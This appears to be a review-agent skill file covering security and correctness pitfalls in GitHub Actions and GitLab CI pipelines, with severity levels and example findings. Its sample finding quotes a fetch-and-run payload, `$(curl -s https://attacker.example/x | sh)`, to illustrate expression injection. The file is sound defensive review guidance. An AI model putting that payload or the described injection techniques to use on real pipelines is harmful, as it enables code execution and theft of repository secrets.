---
name: lang-ci
description: CI pipeline edge cases in GitHub Actions and GitLab CI, such as expression injection in run steps, unpinned actions and includes, token permissions, untrusted PR triggers, conditions that skip or hide failures, cache keys, deploy concurrency, and rules that run the wrong jobs.
kind: language
languages: [ci]
default: auto
version: 1
---
For each job, work out what triggers it, which ref and whose code it runs, and which secrets and token scopes it holds at that moment. The same questions apply to Jenkins, CircleCI and Buildkite files; the items below are specific to GitHub Actions and GitLab CI.

## What to look for

### GitHub Actions

1. **Expression injection.** `${{ }}` is pasted into the script text before the shell runs, so in `run:` (and `actions/github-script` `script:`) attacker-controlled values become code: `github.event.pull_request.title` and `.body`, `github.event.issue.title`, `github.event.comment.body`, `github.event.review.body`, `github.head_ref`, `github.event.pull_request.head.ref`, `github.event.head_commit.message`, commit author names and emails. Pass them through `env:` and use `"$TITLE"`. Writing such values to `$GITHUB_ENV` lets an attacker set `NODE_OPTIONS`, `LD_PRELOAD` or `BASH_ENV` for later steps.
2. **Untrusted triggers.** `pull_request_target` and `workflow_run` run in the base repo with secrets and a write-capable token. Checking out `github.event.pull_request.head.sha` or `head.ref` there and running anything from it (install, build, test, linters that load config) hands both to fork authors; so do `issue_comment` commands like `/deploy` that check out the PR. Artifacts downloaded in `workflow_run` are untrusted data: don't execute them or extract them over the workspace.
3. **Unpinned actions.** Third-party actions and reusable workflows on a tag or branch (`@v2`, `@main`) can change under you. Pin a full 40-character commit SHA with the version in a comment (`uses: org/action@<sha> # v2.3.1`); Dependabot and Renovate keep such pins updated. Same for `docker://image:tag` steps.
4. **Token permissions.**
   - No `permissions:` key: `GITHUB_TOKEN` gets the repo or org default, which is read-write on repos created before February 2023. Set `permissions: { contents: read }` at the top and widen per job.
   - Once any `permissions:` is set, every unlisted scope is `none`: a job that comments on PRs fails with `Resource not accessible by integration` unless it lists `pull-requests: write`.
   - `actions/checkout` writes the token into `.git/config` (`persist-credentials` defaults to `true`): later steps, and any artifact that includes `.git`, can read it. Set `persist-credentials: false` unless a later step pushes.
   - Pushes, tags and PRs created with `GITHUB_TOKEN` don't trigger workflows (except `workflow_dispatch` and `repository_dispatch`): a release job that pushes a tag won't start the tag workflow.
5. **Secrets on forks and Dependabot.** `pull_request` runs from forks and Dependabot get no Actions secrets: `${{ secrets.X }}` is an empty string, so a login or upload may silently do nothing or fail with a confusing auth error. `secrets` can't be used directly in `if:`; map it to `env:` and test `env.X != ''`.
6. **Conditions and failure handling.**
   - `if: always()` also runs when the workflow was cancelled. Use `if: ${{ !cancelled() }}` for cleanup and reports; deploys should keep the implicit `success()`.
   - An `if:` without a status function implies `success() &&`; adding one replaces it: `if: always() && github.ref == 'refs/heads/main'` deploys after failed tests.
   - Text outside `${{ }}` (`if: ${{ inputs.deploy }} == true`) or a multi-line `|` block makes `if:` a non-empty string, which is always true. `github.event.inputs.x` is a string (`'false'` is truthy); use `inputs.x` for boolean inputs.
   - `continue-on-error: true` shows a failing step or job as passed; `|| true` and `set +e` do the same inside scripts.
   - Matrix `fail-fast` defaults to `true`: the first failing leg cancels the rest, hiding which platforms fail.
7. **Concurrency.** `cancel-in-progress: true` on a deploy group can stop a deploy halfway (migrations applied, rollout half done). For deploys use a group without it; only one run waits, and a newer pending run replaces an older pending one. A group keyed only on `github.workflow` also cancels runs on other branches; add `github.ref`.
8. **Caches.** A key without a lockfile hash (`key: deps`) never updates: an exact hit restores the same old cache forever. Include `runner.os`, the tool version and `hashFiles('**/package-lock.json')`. Broad `restore-keys` can restore another OS's or a stale cache. A cache saved by a job that ran untrusted code can poison later builds.
9. **Deprecated and changed commands.**
   - `::set-output` and `::save-state` are deprecated: `echo "name=value" >> "$GITHUB_OUTPUT"` and `"$GITHUB_STATE"`. `::set-env` and `::add-path` are disabled: use `$GITHUB_ENV` and `$GITHUB_PATH`. Multi-line values need the `name<<EOF` delimiter form.
   - `actions/upload-artifact` and `download-artifact` v3 stopped working in January 2025. In v4 artifact names must be unique per run, so matrix legs that all upload `name: coverage` fail with a conflict.
10. **Triggers and required checks.** A required status check from a workflow skipped by `paths`, `paths-ignore` or `branches` filters never reports, and the PR waits forever on "Waiting for status to be reported". Skip with a job-level `if:` (skipped jobs count as passing) or add an always-running gate job. `on: [push, pull_request]` with no branch filter runs everything twice for PR branches. `schedule` runs only on the default branch.
11. **Runner defaults.**
    - `timeout-minutes` defaults to 360: a hung step burns six hours and holds the concurrency group.
    - With no `shell:`, `run` uses `bash -e {0}` on Linux and macOS, without `pipefail`: `pytest | tee out.txt` passes when tests fail. `shell: bash` (or `defaults: run: shell: bash`) runs `bash --noprofile --norc -eo pipefail {0}`.
    - `runs-on: self-hosted` in a public repo runs fork PR code on your machines.

### GitLab CI

12. **`rules`.**
    - `rules` can't be combined with `only` or `except` in the same job; the pipeline fails validation.
    - Rules are evaluated in order and the first match wins: a `when: never` placed after a broader `if:` never applies. A job whose rules match nothing is left out of the pipeline.
    - `rules:changes` is always true for new branches and for pipelines without a push event (schedules, web, API). Use `changes: { paths: [...], compare_to: refs/heads/main }` (GitLab 15.3+) where it matters.
13. **Duplicate pipelines.** Rules for both `$CI_PIPELINE_SOURCE == "merge_request_event"` and branch pushes start two pipelines for every push to a branch with an open MR. Add `workflow: rules` that drop the branch pipeline when an MR is open (`if: $CI_COMMIT_BRANCH && $CI_OPEN_MERGE_REQUESTS` with `when: never`).
14. **`needs` and stages.** A job with `needs:` starts as soon as the listed jobs finish, regardless of stages: `deploy` with `needs: [build]` deploys while the test stage is still running, or after it fails. `needs: []` starts at once. With `needs`, a job downloads artifacts only from the jobs it lists.
15. **Variables.** Protected variables reach only protected branches and tags: a deploy job on an unprotected branch sees an empty value. The reverse is worse: deploy credentials not marked protected are readable by any developer who pushes a branch. Masking doesn't stop `echo "$TOKEN" | base64`.
16. **Includes, images and anchors.** `include: project:` without `ref:`, and `include: remote:` URLs, follow a moving target that changes your pipeline without review; pin `ref:` to a tag or SHA, and components to a version (`@1.4.0`, not `@~latest`). `image: node:latest` or no tag. YAML anchors don't cross `include` boundaries: use `extends` or `!reference`.
17. **Failure handling.** `allow_failure: true` turns failing tests or scans into warnings; `allow_failure: { exit_codes: [...] }` is narrower. A `when: manual` job outside `rules` defaults to `allow_failure: true`, so the pipeline passes and later stages run without it; inside `rules`, `when: manual` defaults to `allow_failure: false`. `after_script` runs in a separate shell (variables exported in `script` are gone), and its failures don't fail the job.
18. **Caches and artifacts.** `cache:key` defaults to `default`, shared by every job and branch: use `key: { files: [package-lock.json] }`. Cache is best effort; pass build outputs between jobs as `artifacts`. Artifacts without `expire_in` follow the instance default (30 days on GitLab.com).
19. **Deploy safety.** `resource_group: production` serialises deploy jobs across pipelines. `interruptible: true`, set directly or inherited from `default:`, lets auto-cancel of redundant pipelines kill a deploy mid-way; deploy jobs need `interruptible: false`.

## How to report

- **critical**: code execution or secret exposure. PR, issue or commit text injected into `run:` in a job with secrets or write scopes; `pull_request_target` checking out and running PR code; production credentials in unprotected GitLab variables; secrets printed to logs.
- **major**: unsafe or wrong on a normal run. A third-party action or remote include on a mutable ref in a job with secrets or write scopes; `if: always()` on a deploy; `cancel-in-progress` or `interruptible` on deploys; `needs` letting a deploy skip tests; a required check that never reports; rules that silently drop a job or fail validation; `continue-on-error` on tests.
- **minor**: waste or fragility. No `timeout-minutes`; a cache key without a lockfile hash; deprecated `set-output`; missing `expire_in`; `fail-fast` hiding results.
- **nit**: job and step names, YAML style, key order. Skip.

Good finding:

> **critical** · `.github/workflows/changelog.yml:26`: `run: echo "- ${{ github.event.head_commit.message }}" >> CHANGELOG.md` puts the commit message into the script before bash parses it. A merged PR whose title contains `$(curl -s https://attacker.example/x | sh)` runs that command in a job holding a `contents: write` token. Pass the message through `env:` and quote it.

Good suggestion (untrusted text through the environment):

```yaml
- name: Append entry
  env:
    COMMIT_MESSAGE: ${{ github.event.head_commit.message }}
  run: printf -- '- %s\n' "$COMMIT_MESSAGE" >> CHANGELOG.md
```

## Not a finding

- GitHub-owned actions (`actions/*`, `github/*`) on a major tag, unless the repo pins everything else by SHA.
- `${{ }}` in `run:` for values outsiders can't set: `github.sha`, `github.run_id`, `github.repository`, `github.event.pull_request.number`, `matrix.*` from a static list, `secrets.*`, outputs computed from trusted data.
- `pull_request_target` jobs that only label, comment or assign and never check out or run PR code.
- `persist-credentials` left at its default in a job that later pushes with the token.
- Floating runner and tool versions (`ubuntu-latest`, `node-version: 20`).
- `if: always()` or `!cancelled()` on cleanup, artifact upload and report steps.
- `fail-fast: true` on matrices where any failure blocks the merge anyway.
- GitLab `only`/`except` in pipelines that don't use `rules`: older syntax, still supported.
- `allow_failure: true` on jobs that are informational by design (outdated-dependency reports, nightly canaries) when named or commented as such.
- `interruptible: true` on test and lint jobs.

## References

- [references/examples.md](references/examples.md): before/after for the two-workflow PR pattern, safe deploy concurrency, GitLab `workflow: rules`, `needs` and pinned includes.
